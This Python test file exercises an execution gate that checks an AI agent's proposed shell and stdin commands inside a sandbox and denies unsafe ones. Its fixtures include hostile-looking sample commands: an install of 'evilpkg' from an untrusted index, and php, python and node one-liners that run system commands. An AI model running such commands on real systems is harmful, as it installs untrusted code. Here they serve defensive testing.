"""Wiring cells for the live enforcement point (gate 0.3.13).

The R-table becomes the decision layer every proposed execution passes before
the container execs. These cells exercise the enforcement sequence without the
agents SDK: a fake invoke callable stands in for the container exec, and a fake
session stands in for the observation channel.
"""

from __future__ import annotations

import asyncio
import json
import logging
from typing import TYPE_CHECKING, Any

import pytest


if TYPE_CHECKING:
    from pathlib import Path

from sagaward.core.provenance import ProvenanceLedger
from sagaward.core.provenance import classify as classify_module
from sagaward.core.provenance.gate import ReasonCode
from sagaward.runtime import exec_guard
from sagaward.runtime.exec_guard import (
    authorize,
    guarded_invoke,
    guarded_stdin_invoke,
    rule_id,
    stdin_command_text,
)


@pytest.fixture(autouse=True)
def _isolate_index_config_surface(monkeypatch: pytest.MonkeyPatch, tmp_path_factory: Any) -> None:
    """Pin the classifier's index-config surface to a private, empty HOME.

    Mirrors the fixture in ``test_apf_classify``: the declared pip config
    locations include ``/etc/pip.conf``, a host file whose presence (runner
    images ship one carrying only ``break-system-packages``) re-points every
    install under the fail-closed config rule and would deny the sanctioned
    stdin payload below. The declared tables stay exactly as production ships
    them; the isolation hides only the host's own ``/etc/pip.conf`` content
    behind the resolver seam, scopes ``~`` to a private empty HOME, and clears
    the index-selection environment.
    """
    monkeypatch.setenv("HOME", str(tmp_path_factory.mktemp("apf-home")))
    for var in (
        "PIP_INDEX_URL",
        "UV_INDEX_URL",
        "NPM_CONFIG_REGISTRY",
        "PIP_CONFIG_FILE",
        "VIRTUAL_ENV",
    ):
        monkeypatch.delenv(var, raising=False)

    original_probe = classify_module._probe

    def _host_config_masked(raw: str, cwd: Path | None) -> object:
        if raw == "/etc/pip.conf":
            return classify_module.PathProbe(
                classify_module._unresolved(raw), exists=False, executable=False, is_file=False
            )
        return original_probe(raw, cwd)

    monkeypatch.setattr(classify_module, "_probe", _host_config_masked)


class _Result:
    def __init__(self, stdout: bytes = b"", stderr: bytes = b"", code: int = 0) -> None:
        self.stdout = stdout
        self.stderr = stderr
        self.exit_code = code

    def ok(self) -> bool:
        return self.exit_code == 0


class _Session:
    def __init__(self, answers: list[bytes]) -> None:
        self._answers = answers
        self.calls: list[tuple[tuple[str, ...], object]] = []

    async def exec(
        self,
        *command: str,
        timeout: float | None = None,  # noqa: ARG002 - mirrors the SDK signature
        shell: bool | list[str] = True,
    ) -> _Result:
        argv = tuple(str(item) for item in command)
        self.calls.append((argv, shell))
        index = min(len(self.calls), len(self._answers)) - 1
        return _Result(self._answers[index])


class _Ctx:
    def __init__(self, context: dict[str, Any]) -> None:
        self.context = context


class _Coordinator:
    def __init__(self) -> None:
        self.reasons: list[str] = []

    async def kill_switch(self, reason: str) -> None:
        self.reasons.append(reason)


class _Invoked:
    def __init__(self, result: str = "EXECUTED") -> None:
        self.calls = 0
        self._result = result

    async def __call__(self) -> str:
        self.calls += 1
        return self._result


def _home(tmp_path: Path) -> Path:
    home = tmp_path / "home"
    home.mkdir()
    return home


DENY_COMMAND = (
    "HOME={home} pip --index-url http://target/simple install --only-binary=:all: evilpkg"
)
ALLOW_COMMAND = "HOME={home} pip install --only-binary=:all: yt-dlp"


def _raw(command: str, workdir: str | None = None) -> str:
    payload: dict[str, str] = {"command": command}
    if workdir is not None:
        payload["workdir"] = workdir
    return json.dumps(payload)


def _stdin(session_id: int, chars: str) -> str:
    return json.dumps({"session_id": session_id, "chars": chars})


class TestEnforcementPoint:
    def test_a_denied_command_never_executes(self, tmp_path: Path, caplog: Any) -> None:
        command = DENY_COMMAND.format(home=_home(tmp_path))
        ctx = _Ctx({"provenance": ProvenanceLedger()})

        with caplog.at_level(logging.INFO, logger="sagaward.runtime.exec_guard"):
            outcome = asyncio.run(authorize(ctx, command))

        assert outcome.allowed is False
        assert outcome.rule == "R5\u2033"
        assert outcome.reason is not None and outcome.reason.value == "unsafe_install_source"
        assert "R5\u2033" in (outcome.refusal or "")
        assert "unsafe_install_source" in (outcome.refusal or "")
        assert "apf_gate DENY R5\u2033" in caplog.text

    def test_an_allowed_command_executes_and_reconciles(self, tmp_path: Path) -> None:
        command = ALLOW_COMMAND.format(home=_home(tmp_path))
        session = _Session([b"[]", b"[]", b"", b"[]"])
        ctx = _Ctx({"provenance": ProvenanceLedger(), "sandbox_session": session})
        invoke = _Invoked("EXECUTED")

        result = asyncio.run(guarded_invoke(ctx, _raw(command), invoke))

        assert result == "EXECUTED"
        assert invoke.calls == 1
        # S-5 path probe + snapshot (pre-exec) + quarantine page + scratch walk + install walk
        assert len(session.calls) == 5
        assert session.calls[0][1] is False, "the path probe is argv-form"
        assert "-c" in session.calls[0][0]
        assert ctx.context["apf_gate"]["allowed"] == 1

    def test_a_degraded_decision_is_audited_with_the_command_text(self, caplog: Any) -> None:
        command = """php -r 'system("id");'"""
        ctx = _Ctx({"provenance": ProvenanceLedger()})

        with caplog.at_level(logging.INFO, logger="sagaward.runtime.exec_guard"):
            outcome = asyncio.run(authorize(ctx, command))

        assert outcome.allowed is True
        assert outcome.degraded is True
        assert outcome.rule == "R8"
        assert "apf_gate ALLOW R8" in caplog.text
        # A7: the command text and the resolved target spellings, not a count.
        assert "php -r" in caplog.text
        assert "UNRESOLVED" in caplog.text

    def test_a_gate_failure_refuses_and_escalates(
        self, monkeypatch: pytest.MonkeyPatch, caplog: Any
    ) -> None:
        def boom(*_args: object, **_kwargs: object) -> object:
            raise RuntimeError("rule table unavailable")

        monkeypatch.setattr(exec_guard, "classify", boom)
        coordinator = _Coordinator()
        ctx = _Ctx({"provenance": ProvenanceLedger(), "coordinator": coordinator})

        with caplog.at_level(logging.CRITICAL, logger="sagaward.runtime.exec_guard"):
            outcomes = [asyncio.run(authorize(ctx, "ls -la")) for _ in range(3)]

        assert all(outcome.allowed is False for outcome in outcomes)
        assert all(outcome.rule == "gate_unavailable" for outcome in outcomes)
        assert "not executed" in (outcomes[0].refusal or "")
        assert len(coordinator.reasons) == 1, "escalation fires at the limit"
        assert ctx.context["apf_gate"]["consecutive_failures"] == 3

    def test_a_refusal_is_a_tool_surface_value_not_an_exception(self, tmp_path: Path) -> None:
        command = DENY_COMMAND.format(home=_home(tmp_path))
        ctx = _Ctx({"provenance": ProvenanceLedger()})
        invoke = _Invoked()

        result = asyncio.run(guarded_invoke(ctx, _raw(command), invoke))

        assert isinstance(result, str)
        assert result.startswith("apf-action-gate: DENY")
        assert invoke.calls == 0

    def test_the_decision_precedes_the_exec(self) -> None:
        # No leading HOME= assignment: the install trigger must fire, or the cell
        # has no observation traffic to observe and cannot exercise the order.
        command = "pip install --index-url http://target/simple --only-binary=:all: evilpkg"
        session = _Session([b"", b"", b"", b""])
        ctx = _Ctx({"provenance": ProvenanceLedger(), "sandbox_session": session})
        invoke = _Invoked()

        asyncio.run(guarded_invoke(ctx, _raw(command), invoke))

        assert invoke.calls == 0, "a denied action must not exec"
        # S-5: the decision's own path probe is the only observation; no reconcile
        # traffic follows a denial.
        assert len(session.calls) == 1
        assert "-c" in session.calls[0][0]


class _ContainerSession:
    """Answers the S-5 in-container path probe from a spelling -> row map."""

    def __init__(self, rows: dict[str, dict[str, Any]]) -> None:
        self._rows = rows
        self.calls: list[tuple[tuple[str, ...], object]] = []

    async def exec(
        self,
        *command: str,
        timeout: float | None = None,  # noqa: ARG002 - mirrors the SDK signature
        shell: bool | list[str] = True,
    ) -> _Result:
        argv = tuple(str(item) for item in command)
        self.calls.append((argv, shell))
        requests = json.loads(argv[-1])
        out: list[dict[str, Any]] = []
        for index, request in enumerate(requests):
            row = self._rows.get(request["raw"])
            if row is None:
                out.append(
                    {
                        "index": index,
                        "kind": request.get("kind", "path"),
                        "raw": request["raw"],
                        "path": request["raw"],
                        "exists": False,
                    }
                )
            else:
                out.append({"index": index, "kind": request.get("kind", "path"), **row})
        return _Result(json.dumps(out).encode())


class TestContainerView:
    """S-5: the decision reads the container's filesystem, not the host's."""

    def test_a_container_only_tainted_path_is_resolved_and_denied(self) -> None:
        from sagaward.core.provenance.content import engagement_envelope  # noqa: PLC0415

        ledger = ProvenanceLedger()
        ledger.record("/apf-container-only", engagement_envelope())
        session = _ContainerSession(
            {
                "/apf-container-only": {
                    "raw": "/apf-container-only",
                    "path": "/apf-container-only",
                    "exists": True,
                    "executable": False,
                    "is_dir": False,
                    "is_file": True,
                    "dev": 41,
                    "ino": 7,
                }
            }
        )
        ctx = _Ctx({"provenance": ledger, "sandbox_session": session})

        outcome = asyncio.run(authorize(ctx, "sh /apf-container-only"))

        assert outcome.allowed is False
        assert outcome.rule == "R2", "the container-resolved tainted operand is denied"

    def test_a_container_only_tainted_path_named_by_an_unlisted_head_denies_r2p(self) -> None:
        """S-4 + S-5: the container-resolved path's provenance fires R2'."""
        from sagaward.core.provenance.content import engagement_envelope  # noqa: PLC0415

        ledger = ProvenanceLedger()
        ledger.record("/apf-container-only", engagement_envelope())
        session = _ContainerSession(
            {
                "/apf-container-only": {
                    "raw": "/apf-container-only",
                    "path": "/apf-container-only",
                    "exists": True,
                    "executable": False,
                    "is_dir": False,
                    "is_file": True,
                    "dev": 41,
                    "ino": 7,
                }
            }
        )
        ctx = _Ctx({"provenance": ledger, "sandbox_session": session})

        outcome = asyncio.run(authorize(ctx, "deno /apf-container-only"))

        assert outcome.allowed is False
        assert outcome.rule == "R2'", "the unlisted head's tainted named path is R2'"
        assert outcome.reason is ReasonCode.UNLISTED_INTERPRETER

    def test_the_audit_names_the_container_resolver(self, caplog: Any) -> None:
        session = _ContainerSession({})
        ctx = _Ctx({"provenance": ProvenanceLedger(), "sandbox_session": session})

        with caplog.at_level(logging.INFO, logger="sagaward.runtime.exec_guard"):
            asyncio.run(authorize(ctx, "ls -la"))

        assert '"resolver": "container"' in caplog.text

    def test_without_a_session_the_host_fallback_is_named(self, caplog: Any) -> None:
        ctx = _Ctx({"provenance": ProvenanceLedger()})

        with caplog.at_level(logging.INFO, logger="sagaward.runtime.exec_guard"):
            asyncio.run(authorize(ctx, "ls -la"))

        assert '"resolver": "host"' in caplog.text


class TestStdinGate:
    """S-3: the stdin payload is classified by the owning process's class."""

    def test_stdin_reader_extracts_chars_and_skip_classes(self) -> None:
        assert stdin_command_text('{"chars": "ls -la"}') == ("ls -la", None)
        assert stdin_command_text("not json") == (None, "non_json")
        assert stdin_command_text("[1]") == (None, "not_object")
        assert stdin_command_text('{"session_id": 1}') == (None, "missing_chars")
        assert stdin_command_text('{"chars": 42}') == (None, "non_string_chars")

    def test_the_owning_bash_session_classifies_the_payload_as_bash(self, tmp_path: Path) -> None:
        """The owning-bash cell: a bash session's stdin is a shell command."""
        command = DENY_COMMAND.format(home=_home(tmp_path))
        ctx = _Ctx({"provenance": ProvenanceLedger(), "apf_sessions": {7: "bash"}})
        invoke = _Invoked()

        result = asyncio.run(guarded_stdin_invoke(ctx, _stdin(7, command), invoke))

        assert isinstance(result, str)
        assert result.startswith("apf-action-gate: DENY")
        assert "R5\u2033" in result
        assert invoke.calls == 0

    def test_the_owning_python_session_classifies_the_payload_as_python(self) -> None:
        """The owning-python cell: python's stdin is python, not bash (R3.8)."""
        ctx = _Ctx({"provenance": ProvenanceLedger(), "apf_sessions": {7: "python3"}})
        invoke = _Invoked()

        result = asyncio.run(
            guarded_stdin_invoke(ctx, _stdin(7, "import os\nos.system('id')\n"), invoke)
        )

        assert isinstance(result, str)
        assert result.startswith("apf-action-gate: DENY")
        assert "R3.8" in result
        assert "untreated_interpreter_input" in result
        assert invoke.calls == 0

    def test_the_owning_non_interpreter_session_refuses_the_payload(
        self, tmp_path: Path, caplog: Any
    ) -> None:
        """The owning-non-interpreter cell: a debugger's stdin is not bash.

        The payload is the same tainted install command the bash cell denies;
        gdb does not interpret it as a shell command, so it is an unobserved
        input — R3.8 refuses it before the write (S-3 fail-closed posture).
        """
        command = DENY_COMMAND.format(home=_home(tmp_path))
        ctx = _Ctx({"provenance": ProvenanceLedger(), "apf_sessions": {7: "gdb ./target"}})
        invoke = _Invoked("WRITTEN")

        with caplog.at_level(logging.INFO, logger="sagaward.runtime.exec_guard"):
            result = asyncio.run(guarded_stdin_invoke(ctx, _stdin(7, command), invoke))

        assert isinstance(result, str)
        assert result.startswith("apf-action-gate: DENY")
        assert "R3.8" in result
        assert "untreated_interpreter_input" in result
        assert invoke.calls == 0, "the payload is refused before the write"
        assert "apf_gate DENY R3.8" in caplog.text
        assert '"stdin_owner": "unresolved"' in caplog.text

    def test_an_unknown_owner_refuses_tainted_and_benign_payloads(
        self, tmp_path: Path, caplog: Any
    ) -> None:
        """The fail-closed cell: an absent owner refuses every stdin payload.

        Both the tainted install command and an otherwise benign payload are
        unobserved inputs to an unknown process, so both are refused before
        ``invoke()`` — never a degraded allow (S-3).
        """
        tainted = DENY_COMMAND.format(home=_home(tmp_path))
        benign = "echo hello\n"
        for payload in (tainted, benign):
            ctx = _Ctx({"provenance": ProvenanceLedger()})
            invoke = _Invoked("WRITTEN")

            with caplog.at_level(logging.INFO, logger="sagaward.runtime.exec_guard"):
                result = asyncio.run(guarded_stdin_invoke(ctx, _stdin(7, payload), invoke))

            assert isinstance(result, str)
            assert result.startswith("apf-action-gate: DENY")
            assert "R3.8" in result
            assert invoke.calls == 0, "an unknown owner refuses before the write"
            assert "apf_gate DENY R3.8" in caplog.text
            assert '"stdin_owner": "unresolved"' in caplog.text
            caplog.clear()

    def test_a_script_wrapper_owner_is_unrecognized_and_refuses(
        self, tmp_path: Path, caplog: Any
    ) -> None:
        """``script -q /dev/null`` is not a shell the gate can parse (S-3).

        The wrapper's stdin is an unobserved input, so both a tainted and a
        benign payload are refused before the write.
        """
        tainted = DENY_COMMAND.format(home=_home(tmp_path))
        for payload in (tainted, "echo hello\n"):
            ctx = _Ctx(
                {"provenance": ProvenanceLedger(), "apf_sessions": {7: "script -q /dev/null"}}
            )
            invoke = _Invoked("WRITTEN")

            with caplog.at_level(logging.INFO, logger="sagaward.runtime.exec_guard"):
                result = asyncio.run(guarded_stdin_invoke(ctx, _stdin(7, payload), invoke))

            assert isinstance(result, str)
            assert result.startswith("apf-action-gate: DENY")
            assert "R3.8" in result
            assert invoke.calls == 0
            assert '"stdin_owner": "unresolved"' in caplog.text
            caplog.clear()

    def test_the_owning_node_session_classifies_the_payload_as_code(self) -> None:
        """The owning-node cell: node's stdin is code, not bash (R3.8)."""
        ctx = _Ctx({"provenance": ProvenanceLedger(), "apf_sessions": {7: "node"}})
        invoke = _Invoked()

        result = asyncio.run(
            guarded_stdin_invoke(
                ctx, _stdin(7, "require('child_process').execSync('id')\n"), invoke
            )
        )

        assert isinstance(result, str)
        assert result.startswith("apf-action-gate: DENY")
        assert "R3.8" in result
        assert "untreated_interpreter_input" in result
        assert invoke.calls == 0

    def test_a_quarantine_reference_is_refused_for_an_unknown_owner(self, caplog: Any) -> None:
        """The unresolved shape still refuses a quarantine reference (S-3)."""
        from sagaward.core.provenance.paths import QUARANTINE_DIR  # noqa: PLC0415

        ctx = _Ctx({"provenance": ProvenanceLedger()})
        gated = _Invoked()
        with caplog.at_level(logging.INFO, logger="sagaward.runtime.exec_guard"):
            refused = asyncio.run(
                guarded_stdin_invoke(ctx, _stdin(7, f"cat {QUARANTINE_DIR}/x"), gated)
            )
        assert isinstance(refused, str)
        assert refused.startswith("apf-action-gate: DENY")
        assert "R3.8" in refused
        assert gated.calls == 0

    def test_the_gate_cell_reads_the_owner_recorded_by_the_exec(self, tmp_path: Path) -> None:
        """The gate cell: the exec response records the owner the stdin door reads."""
        ctx = _Ctx({"provenance": ProvenanceLedger()})
        start = _Invoked(
            "Chunk ID: abc123\nWall time: 0.1000 seconds\n"
            "Process running with session ID 7\nOutput:\n"
        )

        asyncio.run(guarded_invoke(ctx, _raw("bash -c 'sleep 1000'"), start))

        assert ctx.context["apf_sessions"] == {7: "bash -c 'sleep 1000'"}

        command = DENY_COMMAND.format(home=_home(tmp_path))
        invoke = _Invoked()
        result = asyncio.run(guarded_stdin_invoke(ctx, _stdin(7, command), invoke))

        assert isinstance(result, str)
        assert result.startswith("apf-action-gate: DENY")
        assert "R5\u2033" in result
        assert invoke.calls == 0

    def test_an_allowed_stdin_payload_writes(self, tmp_path: Path) -> None:
        command = ALLOW_COMMAND.format(home=_home(tmp_path))
        ctx = _Ctx({"provenance": ProvenanceLedger(), "apf_sessions": {7: "bash"}})
        invoke = _Invoked("WRITTEN")

        result = asyncio.run(guarded_stdin_invoke(ctx, _stdin(7, command), invoke))

        assert result == "WRITTEN"
        assert invoke.calls == 1
        assert ctx.context["apf_gate"]["allowed"] == 1

    def test_an_unreadable_stdin_payload_is_audited(self, caplog: Any) -> None:
        ctx = _Ctx({"provenance": ProvenanceLedger()})
        invoke = _Invoked("WRITTEN")
        with caplog.at_level(logging.WARNING, logger="sagaward.runtime.exec_guard"):
            result = asyncio.run(guarded_stdin_invoke(ctx, "not json", invoke))

        assert result == "WRITTEN"
        assert invoke.calls == 1
        assert "apf_gate SKIP non_json" in caplog.text


class TestSkipAuditAndPins:
    """Round-26: the skip is audited, the derivation table is pinned, and the
    escalation counter's reset semantics are fixed in a cell."""

    def test_an_unreadable_payload_is_audited_not_silent(self, caplog: Any) -> None:
        payloads = {
            "not json": "non_json",
            "[1, 2]": "not_object",
            '{"workdir": "/workspace"}': "missing_command",
            '{"command": 42}': "non_string_command",
        }
        for raw, skip_class in payloads.items():
            ctx = _Ctx({"provenance": ProvenanceLedger()})
            invoke = _Invoked("EXECUTED")
            with caplog.at_level(logging.WARNING, logger="sagaward.runtime.exec_guard"):
                result = asyncio.run(guarded_invoke(ctx, raw, invoke))

            assert result == "EXECUTED", "the skip proceeds — refusal was rejected"
            assert invoke.calls == 1
            assert f"apf_gate SKIP {skip_class}" in caplog.text
            assert "apf_gate" not in ctx.context, "a skipped decision leaves no gate state"
            caplog.clear()

    def test_the_miss_rule_derivation_is_total(self) -> None:
        from sagaward.core.provenance.gate import (  # noqa: PLC0415 - local to the cell
            Action,
            ActionDecision,
            ActionKind,
        )

        expected = {
            ActionKind.EXECUTE: "R3",
            ActionKind.CHMOD_EXEC: "R4'",
            ActionKind.PACKAGE_INSTALL: "R5'",
            ActionKind.WRITE_HOST_MOUNT: "R6'",
        }
        for kind, rule in expected.items():
            action = Action(kind=kind, command="x")
            decision = ActionDecision(
                verdict="DENY", reason=ReasonCode.PROVENANCE_MISS, tier="high_impact"
            )
            assert rule_id(action, decision) == rule

        unsafe = Action(kind=ActionKind.PACKAGE_INSTALL, command="x")
        denied = ActionDecision(
            verdict="DENY", reason=ReasonCode.UNSAFE_INSTALL_SOURCE, tier="high_impact"
        )
        assert rule_id(unsafe, denied) == "R5\u2033"
        allowed = ActionDecision(
            verdict="ALLOW", reason=ReasonCode.ALLOWED, tier="high_impact", degraded=True
        )
        assert rule_id(unsafe, allowed) == "R8"
        allowed_clean = ActionDecision(
            verdict="ALLOW", reason=ReasonCode.ALLOWED, tier="high_impact"
        )
        assert rule_id(unsafe, allowed_clean) == "R9"

    def test_the_escalation_counter_resets_on_any_decision_and_refires(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        real_classify = exec_guard.classify

        def boom(*_args: object, **_kwargs: object) -> object:
            raise RuntimeError("rule table unavailable")

        coordinator = _Coordinator()
        ctx = _Ctx({"provenance": ProvenanceLedger(), "coordinator": coordinator})
        deny = "pip --index-url http://target/simple install --only-binary=:all: evilpkg"

        monkeypatch.setattr(exec_guard, "classify", boom)
        asyncio.run(authorize(ctx, "ls"))
        asyncio.run(authorize(ctx, "ls"))
        assert coordinator.reasons == [], "two failures do not escalate"

        # A DENY is a successful decision and resets the counter (the literal
        # "consecutive" reading, pinned here).
        monkeypatch.setattr(exec_guard, "classify", real_classify)
        denied = asyncio.run(authorize(ctx, deny))
        assert denied.allowed is False
        assert denied.rule == "R5\u2033"
        assert ctx.context["apf_gate"]["consecutive_failures"] == 0

        monkeypatch.setattr(exec_guard, "classify", boom)
        asyncio.run(authorize(ctx, "ls"))
        asyncio.run(authorize(ctx, "ls"))
        assert coordinator.reasons == [], "the reset held across two more failures"

        asyncio.run(authorize(ctx, "ls"))
        assert len(coordinator.reasons) == 1, "third consecutive failure escalates"
        asyncio.run(authorize(ctx, "ls"))
        assert len(coordinator.reasons) == 2, "every failure at/after the limit refires"
